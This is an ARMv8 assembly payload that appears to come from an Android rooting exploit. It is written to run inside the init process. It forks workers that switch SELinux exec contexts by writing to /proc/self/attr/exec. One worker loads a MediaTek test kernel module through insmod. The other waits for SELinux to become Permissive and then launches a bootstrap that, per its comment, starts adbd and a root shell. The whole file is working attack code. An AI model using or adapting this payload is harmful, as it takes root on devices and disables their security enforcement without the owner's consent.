    .arch armv8-a

    .include "include.inc"

    .global payload_data
    .global payload_start
    .global payload_end
    .global payload_len
    .global payload_first_inst_copy

    .data
    .balign 4

payload_data:

mutex_file:
    .asciz "/dev/df4"
vendor_ctx:
    .asciz "u:r:vendor_modprobe:s0"
vendor_ctx_end:
shell_ctx:
    .asciz "u:r:shell:s0"
shell_ctx_end:
attr_exec:
    .asciz "/proc/self/attr/exec"
insmod_path:
    .asciz "/vendor/bin/insmod"
insmod_name:
    .asciz "insmod"
ko_path:
    .asciz "/vendor/lib/modules/mtk_test_cdev.ko"
sh_path:
    .asciz "/system/bin/sh"
sh_name:
    .asciz "sh"
dash_c:
    .asciz "-c"
shell_cmd:
    .asciz "i=0; while [ \"$(getenforce)\" != \"Permissive\" ] && [ $i -lt 20 ]; do sleep 1; i=$((i+1)); done; exec /data/user_de/0/df.rootmin/boot"
env_path:
    .asciz "PATH=/system/bin:/vendor/bin:/system/xbin"

    .balign 4

payload_start:
    stp x0, x1, [sp, #-16]!
    stp x2, x3, [sp, #-16]!
    stp x4, x5, [sp, #-16]!
    stp x6, x7, [sp, #-16]!
    stp x8, x9, [sp, #-16]!
    stp x26, x27, [sp, #-16]!
    stp x28, x29, [sp, #-16]!
    str x30, [sp, #-16]!

    // Only the init main thread may run the payload.
    mov x8, SYS_getuid
    svc 0
    cbnz w0, return

    mov x8, SYS_gettid
    svc 0
    cmp w0, 1
    bne return

    // One-shot mutex for the boot-persistent variant.
    mov x0, -100
    adr x1, mutex_file
    movl x2, (O_CREAT|O_EXCL|O_CLOEXEC)
    mov x3, xzr
    mov x8, #SYS_openat
    svc 0
    tbnz w0, #31, return
    mov x8, #SYS_close
    svc 0

    // Fork the insmod worker.
    mov x0, #SIGCHLD
    mov x1, xzr
    mov x2, xzr
    mov x3, xzr
    mov x4, xzr
    mov x8, #SYS_clone
    svc 0
    cbz w0, insmod_worker

    // Parent forks the shell worker, then returns to init.
    mov x0, #SIGCHLD
    mov x1, xzr
    mov x2, xzr
    mov x3, xzr
    mov x4, xzr
    mov x8, #SYS_clone
    svc 0
    cbz w0, shell_worker
    b return

insmod_worker:
    // Worker A: set exec context to vendor_modprobe.
    mov x0, -100
    adr x1, attr_exec
    movl x2, (O_WRONLY|O_CLOEXEC)
    mov x8, #SYS_openat
    svc 0
    adr x1, vendor_ctx
    mov x2, vendor_ctx_end - vendor_ctx
    mov x8, #SYS_write
    svc 0

    // execve("/vendor/bin/insmod", ["insmod", ko_path, NULL], envp)
    sub sp, sp, #64
    adr x0, insmod_name
    str x0, [sp]
    adr x0, ko_path
    str x0, [sp, #8]
    str xzr, [sp, #16]

    adr x0, env_path
    str x0, [sp, #32]
    str xzr, [sp, #40]

    adr x0, insmod_path
    mov x1, sp
    add x2, sp, #32
    mov x8, #SYS_execve
    svc 0
    b myexit

shell_worker:
    // Worker B: set exec context to shell, wait for Permissive, then
    // hand off to the bootstrap that starts adbd and the root shell.
    mov x0, -100
    adr x1, attr_exec
    movl x2, (O_WRONLY|O_CLOEXEC)
    mov x8, #SYS_openat
    svc 0
    adr x1, shell_ctx
    mov x2, shell_ctx_end - shell_ctx
    mov x8, #SYS_write
    svc 0

    sub sp, sp, #64
    adr x0, sh_name
    str x0, [sp]
    adr x0, dash_c
    str x0, [sp, #8]
    adr x0, shell_cmd
    str x0, [sp, #16]
    str xzr, [sp, #24]
    adr x0, env_path
    str x0, [sp, #32]
    str xzr, [sp, #40]

    adr x0, sh_path
    mov x1, sp
    add x2, sp, #32
    mov x8, #SYS_execve
    svc 0

myexit:
    mov x0, #1
    mov x8, #SYS_exit
    svc 0

return:
    ldr x30, [sp], #16
    ldp x28, x29, [sp], #16
    ldp x26, x27, [sp], #16
    ldp x8, x9, [sp], #16
    ldp x6, x7, [sp], #16
    ldp x4, x5, [sp], #16
    ldp x2, x3, [sp], #16
    ldp x0, x1, [sp], #16

payload_first_inst_copy:
    stp x29, x30, [sp, #-32]!
    b payload_end

payload_end:
payload_len:
    .word payload_end - payload_data
